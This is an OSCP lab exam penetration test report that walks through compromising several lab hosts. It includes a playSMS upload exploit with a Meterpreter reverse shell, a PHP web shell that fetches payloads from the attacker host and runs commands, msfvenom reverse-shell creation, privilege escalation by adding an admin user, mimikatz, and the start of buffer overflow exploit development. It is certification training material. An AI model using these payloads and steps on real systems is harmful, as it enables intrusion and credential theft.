# 00 A4.OSCP OS Exam Report LibSSH&PlaySMS

> Imported from `/tmp/opencode/htb_archives/oscp/OSCP Writeups/00-A4.OSCP-OS-Exam-Report-LibSSH&PlaySMS.pdf`
> Category: `pwn`

## Page 1

Penetration Test Report for Exam


            OSID: XXXXX


           March 21, 2020

## Page 2

Contents


1   Offensive-Security Exam Penetration Test Report                                                  2
    1.1 Introduction . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . .     2
    1.2 Objective . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . .    2
    1.3 Requirements . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . .     2

2   Report – High-Level Summary                                                                      3
    2.1 Report - Recommendations . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . .       3

3   Report – Methodologies                                                                           4
    3.1 Report – Information Gathering . . . . . . . . . . . . . . . . . . . . . . . . . . . . .     4
    3.2 Report – Service Enumeration . . . . . . . . . . . . . . . . . . . . . . . . . . . . . .     4
    3.3 Report – Penetration . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . .     5
        3.3.1 Vulnerability Exploited: PlaySMS sendfromfile.php Authenticated “Filename”
                Field Code Execution . . . . . . . . . . . . . . . . . . . . . . . . . . . . . .      5
                3.3.1.1 System Vulnerable: 192.168.27.44 . . . . . . . . . . . . . . . . . . .        5
                       3.3.1.1.1   Enumeration . . . . . . . . . . . . . . . . . . . . . . . .        5
                       3.3.1.1.2   Foothold . . . . . . . . . . . . . . . . . . . . . . . . . .       6
                       3.3.1.1.3   Getting reverse shell . . . . . . . . . . . . . . . . . . . . .    7
                       3.3.1.1.4   Getting user session . . . . . . . . . . . . . . . . . . . . .     8
                       3.3.1.1.5   Privilege escalation . . . . . . . . . . . . . . . . . . . . .     9
        3.3.2 Vulnerability Exploited: Default XAMP password + Tiki Wiki 15.1 - File Upload . .      10
                3.3.2.1 System Vulnerable: 192.168.27.83 . . . . . . . . . . . . . . . . . . .       10
                       3.3.2.1.1   Enumeration . . . . . . . . . . . . . . . . . . . . . . . .       11
                       3.3.2.1.2   Foothold . . . . . . . . . . . . . . . . . . . . . . . . . .      12
                       3.3.2.1.3   Getting reverse shell . . . . . . . . . . . . . . . . . . . . .   12
                       3.3.2.1.4   Getting user session . . . . . . . . . . . . . . . . . . . . .    13
                       3.3.2.1.5   Privilege escalation . . . . . . . . . . . . . . . . . . . . .    15
                       3.3.2.1.6   Getting Administrator access . . . . . . . . . . . . . . . .      16
        3.3.3 Vulnerability Exploited: Custom application buffer overflow . . . . . . . . . . .      17
                3.3.3.1 System Vulnerable: 192.168.27.110 . . . . . . . . . . . . . . . . . .        17
                       3.3.3.1.1   Exploit development process . . . . . . . . . . . . . . . .       17
                       3.3.3.1.2   Exploiting 192.168.27.110 . . . . . . . . . . . . . . . . . .     24
        3.3.4 Vulnerability Exploited: LibSSH 0.7.6 / 0.8.4 - Unauthorized Access . . . . . . .      26
                3.3.4.1 System Vulnerable: 192.168.27.152 . . . . . . . . . . . . . . . . . .        26
    3.4 Report – Maintaining Access . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . .    28
    3.5 Report – House Cleaning . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . .      29

4   Additional Items Not Mentioned in the Report                                                     30


                                                   1

## Page 3

Chapter 1

Offensive-Security Exam Penetration Test
Report


1.1      Introduction

The Offensive Security Lab and Exam penetration test report contains all efforts that were conducted in
order to pass the Offensive Security course. This report should contain all lab data in the report template
format as well as all items that were used to pass the overall exam. This report will be graded from a
standpoint of correctness and fullness to all aspects of the lab and exam. The purpose of this report is
to ensure that the student has a full understanding of penetration testing methodologies as well as the
technical knowledge to pass the qualifications for the Offensive Security Certified Professional.



1.2      Objective

The objective of this assessment is to perform an internal penetration test against the Offensive Security
Lab and Exam network. The student is tasked with following methodical approach in obtaining access to
the objective goals. This test should simulate an actual penetration test and how you would start from
beginning to end, including the overall report. An example page has already been created for you at the
latter portions of this document that should give you sample information on what is expected to pass
this course. Use the sample report as a guideline to get you through the reporting.



1.3      Requirements

The student will be required to fill out this penetration testing report and include the following sections:

      • Overall High-Level Summary and Recommendations (non-technical)
      • Methodology walk-through and detailed outline of steps taken
      • Each finding with included screenshots, walk-through, sample code, and proof.txt if applicable.
      • Any additional items that were not included




                                                     2

## Page 4

Chapter 2

Report – High-Level Summary

OS-XXXXX was tasked with performing an internal penetration test towards Offensive Security Labs. An
internal penetration test is a dedicated attack against internally connected systems. The focus of this test
is to perform attacks, similar to those of a hacker and attempt to infiltrate Offensive Security’s internal
lab systems – the THINC.local domain. OS-XXXXX overall objective was to evaluate the network, identify
systems, and exploit flaws while reporting the findings back to Offensive Security.

When performing the internal penetration test, there were several alarming vulnerabilities that were
identified on Offensive Security’s network. When performing the attacks, OS-XXXXX was able to gain
access to multiple machines, primarily due to outdated patches and poor security configurations. During
the testing, OS-XXXXX had administrative level access to multiple systems. All systems were successfully
exploited and access granted.



2.1     Report - Recommendations

OS-XXXXX recommends patching the vulnerabilities identified during the testing to ensure that an attacker
cannot exploit these systems in the future. One thing to remember is that these systems require frequent
patching and once patched, should remain on a regular patch program to protect additional vulnerabilities
that are discovered at a later date.




                                                     3

## Page 5

Chapter 3

Report – Methodologies

OS-XXXXX utilized a widely adopted approach to performing penetration testing that is effective in testing
how well the Offensive Security Labs and Exam environments are secure. Below is a breakout of how
OS-XXXXX was able to identify and exploit the variety of systems and includes all individual vulnerabilities
found.



3.1     Report – Information Gathering

The information gathering portion of a penetration test focuses on identifying the scope of the penetration
test. During this penetration test, OS-XXXXX was tasked with exploiting the exam network. The specific IP
addresses were:

Exam Network

192.168.27.44, 192.168.27.46, 192.168.27.83, 192.168.27.110, 192.168.27.152



3.2     Report – Service Enumeration

The service enumeration portion of a penetration test focuses on gathering information about what
services are alive on a system or systems. This is valuable for an attacker as it provides detailed information
on potential attack vectors into a system. Understanding what applications are running on the system
gives an attacker needed information before performing the actual penetration test. In some cases, some
ports may not be listed.

  Server IP Address               Ports Opened
  192.168.27.44                   21/tcp 22/tcp 25/tcp 8787/tcp
  192.168.27.46                   80/tcp 443/tcp 3306/tcp 5800/tcp 5900/tcp 8081/tcp
  192.168.27.83                   135/tcp 3306/tcp 8080/tcp
  192.168.27.110                  135/tcp 554/tcp 2869/tcp 4455/tcp 5357/tcp 10243/tcp
  192.168.27.152                  22/tcp 25/tcp 111/tcp 2049/tcp 3306/tcp 7337/tcp 42601/tcp
                                  43633/tcp 52229/tcp 59589/tcp




                                                      4

## Page 6

3.3        Report – Penetration

The penetration testing portions of the assessment focus heavily on gaining access to a variety of systems.
During this penetration test, OS-XXXXX was able to successfully gain access to 4 out of the 5 systems.


3.3.1       Vulnerability Exploited: PlaySMS sendfromfile.php Authenticated “File-
            name” Field Code Execution

3.3.1.1     System Vulnerable: 192.168.27.44

Vulnerability Explanation:

playSMS running on http://192.168.27.44:8787/2315e8131432505230f581cf689e783a/index.php?app=
main&inc=core_auth&route=login allows any registered user to upload any file because of not proper
validation of file in sendfromfile.php

Privilege Escalation Vulnerability:

Linux Kernel < 4.13.9 (Ubuntu 16.04 / Fedora 27) - Local Privilege Escalation. The check_alu_op
function in kernel/bpf/verifier.c in the Linux kernel through 4.14.8 allows local users to cause
a denial of service (memory corruption) or possibly have unspecified other impact by leveraging incorrect
sign extension.

Vulnerability Fix:

        • Don’t use default credentials.
        • Upgrade playSMS to version 1.4.3.
        • Upgrade to the most recent kernel available for the system or update the system to the supported
          version.

Severity: Critical

Proof Of Concept Code:

        • https://www.exploit-db.com/exploits/42003
        • https://www.exploit-db.com/exploits/45010

Steps to exploit the system:


3.3.1.1.1     Enumeration

    1. Discovered opened ports:
    1     # masscan -i tun0 192.168.27.44 -p0-65535 --rate 1000
    2
    3     Starting masscan 1.0.5 (http://bit.ly/14GZzcT) at 2020-03-01 10:24:02 GMT
    4      -- forced options: -sS -Pn -n --randomize-hosts -v --send-eth
    5     Initiating SYN Stealth Scan
    6     Scanning 1 hosts [65536 ports/host]
    7     Discovered open port 22/tcp on 192.168.27.44
    8     Discovered open port 25/tcp on 192.168.27.44
    9     Discovered open port 8787/tcp on 192.168.27.44
   10     Discovered open port 21/tcp on 192.168.27.44




                                                      5

## Page 7

2. Some default Apache web page on port 8787:




   3. http://192.168.27.44:8787/robots.txt revealed some hidden directory:
   1   User-agent: Googlebot
   2   Disallow: /
   3   User-agent: googlebot-image
   4   Disallow: /
   5   User-agent: googlebot-mobile
   6   Disallow: /
   7   User-agent: MSNBot
   8   Disallow: /
   9   User-agent: Slurp
  10   Disallow: /
  11   User-agent: Teoma
  12   Disallow: /
  13   User-agent: Gigabot
  14   Disallow: /
  15   User-agent: Robozilla
  16   Disallow: /
  17   User-agent: Nutch
  18   Disallow: /
  19   User-agent: ia_archiver
  20   Disallow: /
  21   User-agent: baiduspider
  22   Disallow: /
  23   User-agent: naverbot
  24   Disallow: /
  25   User-agent: yeti
  26   Disallow: /
  27   User-agent: yahoo-mmcrawler
  28   Disallow: /
  29   User-agent: psbot
  30   Disallow: /
  31   User-agent: yahoo-blogs/v3.9
  32   Disallow: /
  33   User-agent: *
  34   Disallow: /
  35   Disallow: /2315e8131432505230f581cf689e783a/


   4. There is playSMS running on http://192.168.27.44:8787/2315e8131432505230f581cf689e783a/
      index.php?app=main&inc=core_auth&route=login


3.3.1.1.2   Foothold

   1. Web page allows us to login using default credentials admin/admin:




                                                      6

## Page 8

2. According to https://www.exploit-db.com/exploits/42003 we can upload any file as registered
      user.


3.3.1.1.3    Getting reverse shell

   1. Try meterpreter payload:
   1   msf5 exploit(multi/handler) > use exploit/multi/http/playsms_filename_exec
   2   msf5 exploit(multi/http/playsms_filename_exec) > options
   3
   4   Module options (exploit/multi/http/playsms_filename_exec):
   5
   6        Name      Current Setting Required Description
   7        ----      --------------- -------- -----------
   8        PASSWORD  admin            yes       Password to authenticate with
   9        Proxies                    no        A proxy chain of format
            ,→ type:host:port[,type:host:port][...]
  10        RHOSTS                     yes       The target host(s), range CIDR identifier, or hosts file
            ,→ with syntax 'file:<path>'
  11        RPORT     80               yes       The target port (TCP)
  12        SSL       false            no        Negotiate SSL/TLS for outgoing connections
  13        TARGETURI /                yes       Base playsms directory path
  14        USERNAME  admin            yes       Username to authenticate with
  15        VHOST                      no        HTTP server virtual host
  16
  17
  18   Payload options (php/meterpreter/reverse_tcp):
  19
  20        Name    Current Setting   Required   Description
  21        ----    ---------------   --------   -----------
  22        LHOST   192.168.19.27     yes        The listen address (an interface may be specified)
  23        LPORT   4444              yes        The listen port
  24
  25
  26   Exploit target:
  27
  28        Id   Name
  29        --   ----
  30        0    PlaySMS 1.4
  31
  32
  33   msf5 exploit(multi/http/playsms_filename_exec) > set RHOST 192.168.27.44
  34   RHOST => 192.168.27.44
  35   msf5 exploit(multi/http/playsms_filename_exec) > set RPORT 8787
  36   RPORT => 8787
  37   msf5 exploit(multi/http/playsms_filename_exec) > set TARGETURI /2315e8131432505230f581cf689e783a/
  38   TARGETURI => /2315e8131432505230f581cf689e783a/
  39   msf5 exploit(multi/http/playsms_filename_exec) >


   2. Ran it and got the reverse shell:
   1   msf5 exploit(multi/http/playsms_filename_exec) > run
   2
   3   [*] Started reverse TCP handler on 192.168.19.27:4444



                                                        7

## Page 9

4   [+] Authentication successful : [ admin : admin ]
   5   [*] Sending stage (38288 bytes) to 192.168.27.44
   6   [*] Meterpreter session 2 opened (192.168.19.27:4444 -> 192.168.27.44:42802) at 2020-03-01
       ,→ 11:46:49 +0000
   7
   8   meterpreter >




3.3.1.1.4   Getting user session

   1. Collected local.txt:
   1   www-data@textian:/home$ cd textian
   2   cd textian
   3   www-data@textian:/home/textian$ ls -la
   4   ls -la
   5   total 32
   6   drwxr-xr-x 3 textian textian 4096 Mar 20 2019 .
   7   drwxr-xr-x 3 root    root    4096 Jan 29 2019 ..
   8   -rw------- 1 textian textian    1 Mar 20 2019 .bash_history
   9   -rw-r--r-- 1 textian textian 220 Jan 29 2019 .bash_logout
  10   -rw-r--r-- 1 textian textian 3771 Jan 29 2019 .bashrc
  11   drwx------ 2 textian textian 4096 Jan 29 2019 .cache
  12   -rw-r--r-- 1 textian textian 655 Jan 29 2019 .profile
  13   -rw-r--r-- 1 root    root      32 Feb 29 08:14 local.txt
  14   www-data@textian:/home/textian$ cat local.txt
  15   cat local.txt
  16   23c132198dc685bc76502fcc962a23f1www-data@textian:/home/textian$ ifconfig
  17   ifconfig
  18   ens160    Link encap:Ethernet HWaddr 00:50:56:8a:eb:a4
  19             inet addr:192.168.27.44 Bcast:192.168.27.255 Mask:255.255.255.0
  20             inet6 addr: fe80::250:56ff:fe8a:eba4/64 Scope:Link
  21             UP BROADCAST RUNNING MULTICAST MTU:1500 Metric:1
  22             RX packets:866764 errors:0 dropped:2505 overruns:0 frame:0
  23             TX packets:615277 errors:0 dropped:0 overruns:0 carrier:0
  24             collisions:0 txqueuelen:1000
  25             RX bytes:88846910 (88.8 MB) TX bytes:136006832 (136.0 MB)
  26
  27   lo        Link encap:Local Loopback
  28             inet addr:127.0.0.1 Mask:255.0.0.0
  29             inet6 addr: ::1/128 Scope:Host
  30             UP LOOPBACK RUNNING MTU:65536 Metric:1
  31             RX packets:2880 errors:0 dropped:0 overruns:0 frame:0
  32             TX packets:2880 errors:0 dropped:0 overruns:0 carrier:0
  33             collisions:0 txqueuelen:1
  34             RX bytes:243768 (243.7 KB) TX bytes:243768 (243.7 KB)
  35
  36   www-data@textian:/home/textian$




                                                   8

## Page 10

3.3.1.1.5    Privilege escalation

Trying https://www.exploit-db.com/exploits/45010:

       • Compiled:
   1    $ gcc -o 45010 45010.c
   2    gcc -o 45010 45010.c


       • Ran. Worked!:
   1    www-data@textian:/tmp$ ./45010
   2    ./45010
   3    id
   4    uid=0(root) gid=0(root) groups=0(root),33(www-data)
   5    ifconfig
   6    ens160    Link encap:Ethernet HWaddr 00:50:56:8a:eb:a4
   7              inet addr:192.168.27.44 Bcast:192.168.27.255 Mask:255.255.255.0
   8              inet6 addr: fe80::250:56ff:fe8a:eba4/64 Scope:Link
   9              UP BROADCAST RUNNING MULTICAST MTU:1500 Metric:1
  10              RX packets:864178 errors:0 dropped:2505 overruns:0 frame:0
  11              TX packets:613443 errors:0 dropped:0 overruns:0 carrier:0
  12              collisions:0 txqueuelen:1000
  13              RX bytes:88630119 (88.6 MB) TX bytes:135845905 (135.8 MB)
  14
  15    lo        Link encap:Local Loopback




                                                   9

## Page 11

16               inet addr:127.0.0.1 Mask:255.0.0.0
  17               inet6 addr: ::1/128 Scope:Host
  18               UP LOOPBACK RUNNING MTU:65536 Metric:1
  19               RX packets:2880 errors:0 dropped:0 overruns:0 frame:0
  20               TX packets:2880 errors:0 dropped:0 overruns:0 carrier:0
  21               collisions:0 txqueuelen:1
  22               RX bytes:243768 (243.7 KB) TX bytes:243768 (243.7 KB)
  23
  24     cd /root
  25     cat proof.txt
  26     8abe48ec4f84368c314031d4f3fe2535




3.3.2      Vulnerability Exploited: Default XAMP password + Tiki Wiki 15.1 - File Upload

3.3.2.1    System Vulnerable: 192.168.27.83

Vulnerability Explanation:

http://192.168.27.83:8080/tiki/ is running vulnerable version 15.1. Although the service protected from
simple enumeration with basic authentification the last is weak default admin/admin credentials.
http://192.168.27.83:8080/tiki/README reveals actual version running.

Privilege Escalation Vulnerability:

SentryHD 02.01.12e Privilege Escalation. UPSMan is running on autostart as System. Using Execute
Command File we can execute commands on Scheduled system shutdown and because UPSMan is
running as SYSTEM we execute them as Priveleged user.

Vulnerability Fix:

       • Don’t use default credentials.


                                                     10

## Page 12

• Upgrade Tiki Wiki to version 15.2 or later.
        • Upgrade SentryHD to version 02.01.12g or later.

Severity: Critical

Proof Of Concept Code:

        • https://www.exploit-db.com/exploits/40053
        • https://www.exploit-db.com/exploits/41090

Steps to exploit the system:


3.3.2.1.1     Enumeration

    1. Page at http://192.168.27.83:8080/dashboard/ requires authentication, but providing
       admin/admin let us to proceed.

    2. Web page scan result:
    1     # ffuf -w
          ,→ /usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-directories-lowercase.txt -u
          ,→ ”http://192.168.27.83:8080/FUZZ” -H ”Authorization: Basic YWRtaW46YWRtaW4=” -fc 404
    2
    3      /'___\ /'___\ /'___\
    4      /\ \__/ /\ \__/ __ __ /\ \__/
    5      \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
    6      \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
    7      \ \_\ \ \_\ \ \____/ \ \_\
    8      \/_/ \/_/ \/___/ \/_/
    9
   10      v1.0.1
   11     ________________________________________________
   12
   13      :: Method : GET
   14      :: URL : http://192.168.27.83:8080/FUZZ
   15      :: Header : Authorization: Basic YWRtaW46YWRtaW4=
   16      :: Follow redirects : false
   17      :: Calibration : false
   18      :: Timeout : 10
   19      :: Threads : 40
   20      :: Matcher : Response status: 200,204,301,302,307,401,403
   21      :: Filter : Response status: 404
   22     ________________________________________________
   23
   24     img [Status: 301, Size: 344, Words: 22, Lines: 10]
   25     webalizer [Status: 403, Size: 1046, Words: 102, Lines: 43]
   26     phpmyadmin [Status: 403, Size: 1205, Words: 127, Lines: 46]
   27     dashboard [Status: 301, Size: 350, Words: 22, Lines: 10]
   28     xampp [Status: 301, Size: 346, Words: 22, Lines: 10]
   29     licenses [Status: 403, Size: 1205, Words: 127, Lines: 46]
   30      [Status: 403, Size: 1046, Words: 102, Lines: 43]
   31     con [Status: 403, Size: 1046, Words: 102, Lines: 43]
   32     aux [Status: 403, Size: 1046, Words: 102, Lines: 43]
   33     tiki [Status: 301, Size: 345, Words: 22, Lines: 10]
   34     prn [Status: 403, Size: 1046, Words: 102, Lines: 43]
   35     server-info [Status: 200, Size: 98645, Words: 6091, Lines: 1140]
   36     :: Progress: [26584/26584] :: Job [1/1] :: 276 req/sec :: Duration: [0:01:36] :: Errors: 2 ::


    3. Discovered Tiki default home page at http://192.168.27.83:8080/tiki/tiki-index.php

    4. Tiki version diclosured at http://192.168.27.83:8080/tiki/README:
    1     Tiki! The wiki with a lot of features!
    2     Version 15.1




                                                      11

## Page 13

3.3.2.1.2   Foothold

   1. Trying exploit from https://www.exploit-db.com/exploits/40053 with slight patching:
   1   # diff -u /usr/share/exploitdb/exploits/php/webapps/40053.py 40053.py
   2   --- /usr/share/exploitdb/exploits/php/webapps/40053.py 2020-02-19 14:42:42.000000000 +0000
   3   +++ 40053.py    2020-02-29 15:49:35.753042197 +0000
   4   @@ -6,10 +6,10 @@
   5    import json
   6    from requests.auth import HTTPBasicAuth
   7
   8   -url = 'http://192.168.1.152:8080/tiki/vendor_extra/elfinder/php/connector.minimal.php'
   9   +url = 'http://192.168.27.83:8080/tiki/vendor_extra/elfinder/php/connector.minimal.php'
  10
  11    headers = {
  12   - 'Host': '192.168.1.152:8080',
  13   + 'Host': '192.168.27.83:8080',
  14    'User-Agent': 'Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1)',
  15    'Content-Type': 'multipart/form-data; boundary=_Part_1337'
  16    }
  17   @@ -24,10 +24,10 @@
  18    '--_Part_1337\n'
  19    'Content-Disposition: form-data; name=”upload[]”; filename=”evil.php”\n'
  20    'Content-Type: application/octet-stream)\n\n'
  21   - '/*<?php /**/ error_reporting(0); if (isset($_REQUEST[”fupload”])) {
       ,→ file_put_contents($_REQUEST[”fupload”], file_get_contents(”http://192.168.1.10/” .
       ,→ $_REQUEST[”fupload”]));};if (isset($_REQUEST[”fexec”])) { echo ”<pre>” .
       ,→ shell_exec($_REQUEST[”fexec”]) . ”</pre>”;};\n'
  22   + '/*<?php /**/ error_reporting(0); if (isset($_REQUEST[”fupload”])) {
       ,→ file_put_contents($_REQUEST[”fupload”], file_get_contents(”http://192.168.19.27/” .
       ,→ $_REQUEST[”fupload”]));};if (isset($_REQUEST[”fexec”])) { echo ”<pre>” .
       ,→ shell_exec($_REQUEST[”fexec”]) . ”</pre>”;};\n'
  23    '--_Part_1337--\n'
  24    )
  25
  26    # If your target uses authentication then use:
  27   -# upload = requests.post(url, headers=headers, data=payload, auth=('admin', 'admin'))
  28   -upload = requests.post(url, headers=headers, data=payload)
  29   \ No newline at end of file
  30   +upload = requests.post(url, headers=headers, data=payload, auth=('admin', 'admin'))
  31   +#upload = requests.post(url, headers=headers, data=payload)


   2. Trigger the exploit:
   1   # python ./40053.py


   3. It didn’t produce any output, but PHP was created on http://192.168.27.83:8080/tiki/vendor_extra/
      elfinder/files/evil.php

   4. We can verify it on http://192.168.27.83:8080/tiki/vendor_extra/elfinder/files/evil.php?fexec=
      whoami:
   1   /*
   2
   3   tiki\steve




3.3.2.1.3   Getting reverse shell

                                                   12

## Page 14

1. Create payload:
   1   # msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.19.27 LPORT=4444 -f exe -o
       ,→ mrev.exe
   2   [-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
   3   [-] No arch selected, selecting arch: x64 from the payload
   4   No encoder or badchars specified, outputting raw payload
   5   Payload size: 510 bytes
   6   Final size of exe file: 7168 bytes
   7   Saved as: mrev.exe


   2. Start Python webserver in the same folder where mrev.exe was saved:
   1   # python3 -m http.server 80


   3. Upload payload to the box opening http://192.168.27.83:8080/tiki/vendor_extra/elfinder/files/
      evil.php?fupload=mrev.exe

   4. Update payload type on multi/handler and start it:
   1   msf5 exploit(multi/handler) > set payload windows/x64/meterpreter/reverse_tcp
   2   payload => windows/x64/meterpreter/reverse_tcp
   3   msf5 exploit(multi/handler) > run
   4
   5   [*] Started reverse TCP handler on 192.168.19.27:4444


   5. Trigger reverse shell on http://192.168.27.83:8080/tiki/vendor_extra/elfinder/files/evil.php?fexec=
      ./mrev.exe:
   1   msf5 exploit(multi/handler) > run
   2
   3   [*] Started reverse TCP handler on 192.168.19.27:4444
   4   [*] Sending stage (206403 bytes) to 192.168.27.83
   5   [*] Meterpreter session 8 opened (192.168.19.27:4444 -> 192.168.27.83:49158) at 2020-02-29
       ,→ 21:07:30 +0000
   6
   7
   8   meterpreter >




3.3.2.1.4   Getting user session

   1. From Meterpreter shell collect data:
   1   C:\>dir local.txt /s
   2   dir local.txt /s
   3    Volume in drive C has no label.
   4    Volume Serial Number is 86AA-C7A8
   5
   6    Directory of C:\Users\Steve\Desktop
   7
   8   02/29/2020 08:58 AM 32 local.txt
   9    1 File(s) 32 bytes
  10
  11    Total Files Listed:
  12    1 File(s) 32 bytes
  13    0 Dir(s) 2,641,825,792 bytes free
  14
  15   C:\>cd C:\Users\Steve\Desktop
  16   cd C:\Users\Steve\Desktop
  17
  18   C:\Users\Steve\Desktop>type local.txt
  19   type local.txt
  20   807e572df11c9e8102a9ed135c394e09
  21   C:\Users\Steve\Desktop>ipconfig
  22   ipconfig
  23




                                                   13

## Page 15

24   Windows IP Configuration
25
26
27   Ethernet adapter Ethernet0:
28
29    Connection-specific DNS Suffix . :
30    IPv4 Address. . . . . . . . . . . : 192.168.27.83
31    Subnet Mask . . . . . . . . . . . : 255.255.255.0
32    Default Gateway . . . . . . . . . : 192.168.27.254
33
34   Tunnel adapter isatap.{C11DA5AB-3778-4491-9138-FF9C3241C01B}:
35
36    Media State . . . . . . . . . . . : Media disconnected
37    Connection-specific DNS Suffix . :
38
39   C:\Users\Steve\Desktop>




                                                 14

## Page 16

3.3.2.1.5    Privilege escalation

   1. Confirmed that we can get credentials from c:\Program Files (x86)\SentryHD\config.ini:
   1     PS > type ”c:\Program Files (x86)\SentryHD\config.ini”
   2     [Format]
   3     Version=2
   4     Restart=No
   5     [Configuration]
   6     Stop Service=No
   7     Language=0
   8     [System]
   9     Install Date=06/01/2018
  10     Location=
  11     Description=
  12     Contactor=
  13     Name=
  14     [Web]
  15     HTTP Port=80
  16     HTTPS Port=443
  17     Enable HTTP=Yes
  18     Enable HTTPS=Yes
  19     Web Refresh=3
  20     User0=admin
  21     Password0=password
  22     User1=device
  23     Password1=password
  24     User2=user
  25     Password2=password


   2. The box doesn’t have Python installed. Need to convert Python’s exploit to binary file:

       • Patch the exploit to add password for newly created account:
   1     diff -u .\41090.py.orig .\41090.py
   2     --- .\41090.py.orig     Sun Mar 01 00:51:02 2020
   3     +++ .\41090.py Sun Mar 01 01:27:06 2020
   4     @@ -33,7 +33,8 @@
   5      import subprocess
   6      import time
   7
   8     -new_user_name = ”hacked”
   9     +new_user_name = ”pwn”
  10     +new_user_password = ”pwn”
  11
  12      print ”SentryHD 02.01.12e Privilege Escalation”
  13      print ”by Kacper Szurek”
  14     @@ -62,7 +63,7 @@
  15
  16      bat_path = os.path.dirname(os.path.abspath(__file__))+”\\create_user.bat”
  17      payload = open(bat_path, ”w”)
  18     -payload.write(”net user {} /add\n”.format(new_user_name))
  19     +payload.write(”net user {} {} /add\n”.format(new_user_name, new_user_password))
  20      payload.write(”net localgroup Administrators {} /add”.format(new_user_name))
  21      payload.close()


       • Convert to a binary:
   1     λ pyinstaller.exe --onefile .\41090.py
   2     532 INFO: PyInstaller: 3.6
   3     547 INFO: Python: 2.7.17
   4     547 INFO: Platform: Windows-7-6.1.7601-SP1
   5     ...
   6     18922 INFO: Appending archive to EXE C:\Users\John\Downloads\dist\41090.exe
   7     19453 INFO: Building EXE from EXE-00.toc completed successfully.


   3. Uploads the binary to the box:




                                                     15

## Page 17

1   meterpreter > upload /tmp/41090.exe
   2   [*] uploading : /tmp/41090.exe -> 41090.exe
   3   [*] Uploaded 3.93 MiB of 3.93 MiB (100.0%): /tmp/41090.exe -> 41090.exe
   4   [*] uploaded   : /tmp/41090.exe -> 41090.exe
   5   meterpreter > dir
   6   Listing: C:\xampp\htdocs\tiki\vendor_extra\elfinder\files
   7   =========================================================
   8
   9   Mode               Size      Type   Last modified               Name
  10   ----               ----      ----   -------------               ----
  11   40777/rwxrwxrwx    0         dir    2019-02-01 16:19:12 +0000   .quarantine
  12   40777/rwxrwxrwx    0         dir    2019-02-01 16:19:12 +0000   .tmb
  13   100777/rwxrwxrwx   4116068   fil    2020-03-01 09:36:07 +0000   41090.exe
  14   100666/rw-rw-rw-   7501      fil    2020-02-29 20:56:42 +0000   evil.php
  15   100666/rw-rw-rw-   36696     fil    2020-03-01 08:07:50 +0000   mimidrv.sys
  16   100777/rwxrwxrwx   1250056   fil    2020-03-01 08:07:44 +0000   mimikatz.exe
  17   100666/rw-rw-rw-   46856     fil    2020-03-01 08:07:37 +0000   mimilib.dll
  18   100777/rwxrwxrwx   7168      fil    2020-02-29 21:05:54 +0000   mrev.exe
  19
  20   meterpreter >


   4. Run the exploit:
   1   PS > .\41090.exe
   2   SentryHD 02.01.12e Privilege Escalation
   3   by Kacper Szurek
   4   http://security.szurek.pl/
   5   https://twitter.com/KacperSzurek
   6   [+] Find admin user: 'admin' and password: 'password'
   7   [+] Create payload: C:\xampp\htdocs\tiki\vendor_extra\elfinder\files\create_user.bat
   8   [+] Set shutdown time: 03/01/2020 01:38
   9   [+] Waiting for user creation
  10   . . . . . . . . . . . . . . . . . . . . . . . . . . . . . . .
  11   [+] Account created, cancel shutdown
  12   [+] OK
  13   PS >




3.3.2.1.6   Getting Administrator access

   1. Connect with proxychains and rdesktop:




                                                      16

## Page 18

2. Get proof.txt:
    1   C:\Users\Administrator\Desktop>ipconfig
    2
    3   Windows IP Configuration
    4
    5
    6   Ethernet adapter Ethernet0:
    7
    8       Connection-specific DNS Suffix . :
    9       IPv4 Address. . . . . . . . . . . : 192.168.27.83
   10       Subnet Mask . . . . . . . . . . . : 255.255.255.0
   11       Default Gateway . . . . . . . . . : 192.168.27.254
   12
   13   Tunnel adapter isatap.{C11DA5AB-3778-4491-9138-FF9C3241C01B}:
   14
   15       Media State . . . . . . . . . . . : Media disconnected
   16       Connection-specific DNS Suffix . :
   17
   18   C:\Users\Administrator\Desktop>type proof.txt
   19   3afe3cef253720b01f702e699d5ce0f3
   20   C:\Users\Administrator\Desktop>




        3.3.3     Vulnerability Exploited: Custom application buffer overflow

3.3.3.1     System Vulnerable: 192.168.27.110

Vulnerability Explanation:

Custom application running on port 4455 is vulnerable to buffer overflow when passing long string to
OVRFLW command.

Vulnerability Fix:

No known fix exists. Remove vulnerable application.

Severity: Critical

Steps to exploit the system:


3.3.3.1.1    Exploit development process

                                                     17

## Page 19

3.3.3.1.1.1   Foothold

   1. There is a vulnerable application example on Desktop at 192.168.27.111. Tried poc.py while run-
      ning the application in Immunity debugger and was able to confirm the crash: EIP was overwritten
      by A’s.

   2. Replaced A’s with random string of 3000 bytes generated with such python code:
   1   >>> from pwn import *
   2   >>> cyclic(3000)


   3. Repeated the crash and was able to find exact offset where EIP injection begins:




   1   >>> import pwn
   2   >>> pwn.cyclic_find(0x706D6161)
   3   1257
   4   >>>


   4. Updated PoC and was able to replicate EIP control:
   1   #!/usr/bin/python
   2
   3   import sys, socket
   4
   5   if len(sys.argv) < 2:
   6       print ”\nUsage: ” + sys.argv[0] + ” <HOST>\n”
   7       sys.exit()
   8
   9   cmd = ”OVRFLW ”
  10   offset = ”A” * 1257
  11   EIP = ”B” * 4
  12   payload = ”C” * (3000 - 1257 - 4)
  13   end = ”\r\n”
  14
  15   buffer = cmd + offset + EIP + payload + end
  16




                                                     18

## Page 20

17   s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
18   s.connect((sys.argv[1], 4455))
19   s.send(buffer)
20   s.recv(1024)
21   s.close()




 5. ESP is pointing to the beginning of C’s which is exactly what we need:




 6. Let’s find jmp esp instruction:




                                                 19

## Page 21

1   # /usr/share/metasploit-framework/tools/exploit/nasm_shell.rb
2   nasm > jmp esp
3   00000000 FFE4               jmp esp
4   nasm >




1   Log data, item 3
2    Address=56526683
